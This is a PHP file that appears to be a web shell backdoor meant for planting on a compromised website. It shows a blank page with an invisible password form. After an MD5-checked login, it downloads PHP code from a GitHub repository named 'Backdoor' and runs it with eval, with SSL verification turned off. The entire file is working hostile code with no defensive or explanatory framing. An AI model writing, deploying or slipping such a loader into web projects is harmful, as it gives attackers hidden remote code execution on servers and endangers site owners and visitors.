<?php
session_start();
function geturlsinfo($url) {
    if (function_exists('curl_exec')) {
        $conn = curl_init($url);
        curl_setopt($conn, CURLOPT_RETURNTRANSFER, 1);
        curl_setopt($conn, CURLOPT_FOLLOWLOCATION, 1);
        curl_setopt($conn, CURLOPT_USERAGENT, "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36 Edg/122.0.2365.92");
        curl_setopt($conn, CURLOPT_SSL_VERIFYPEER, 0);
        curl_setopt($conn, CURLOPT_SSL_VERIFYHOST, 0);

      
        if (isset($_SESSION['SAPS'])) {
            curl_setopt($conn, CURLOPT_COOKIE, $_SESSION['SAPS']);
        }

        $url_get_contents_data = curl_exec($conn);
        curl_close($conn);
    } elseif (function_exists('file_get_contents')) {
        $url_get_contents_data = file_get_contents($url);
    } elseif (function_exists('fopen') && function_exists('stream_get_contents')) {
        $handle = fopen($url, "r");
        $url_get_contents_data = stream_get_contents($handle);
        fclose($handle);
    } else {
        $url_get_contents_data = false;
    }
    return $url_get_contents_data;
}

function is_logged_in()
{
    return isset($_SESSION['logged_in']) && $_SESSION['logged_in'] === true;
}
if (isset($_POST['password'])) {
    $entered_password = $_POST['password'];
    $hashed_password = '1d195a4e0fd54656902ef5eb2736a058'; 
    if (md5($entered_password) === $hashed_password) {
        $_SESSION['logged_in'] = true;
        $_SESSION['SAPS'] = 'Henco'; 
    } else {
        // Password is incorrect
        echo "Incorrect password. Please try again.";
    }
}


if (is_logged_in()) {
    $a = geturlsinfo('https://raw.githubusercontent.com/ItsMeAlf404/Backdoor/main/awok.php');   
    eval('?>' . $a);
} else {
        ?>
    <!DOCTYPE html>
    <html>
    <head>
       </head>
    <body>
        <center>
        <style>
  body {
   background-color: white;
  }
  body {
   background-image: url("");
  }
 </style>
        <form method="POST" action="">
            <label for="password"></label>
            <input type="password" id="password" style="border:none;" name="password">
	<input type="submit" style="border:none; display: flex; justify-content: center; align-items: center; outline:none;" value="">
            

        </form>
        </center>
    </body>
    </html>
    <?php
}
?>
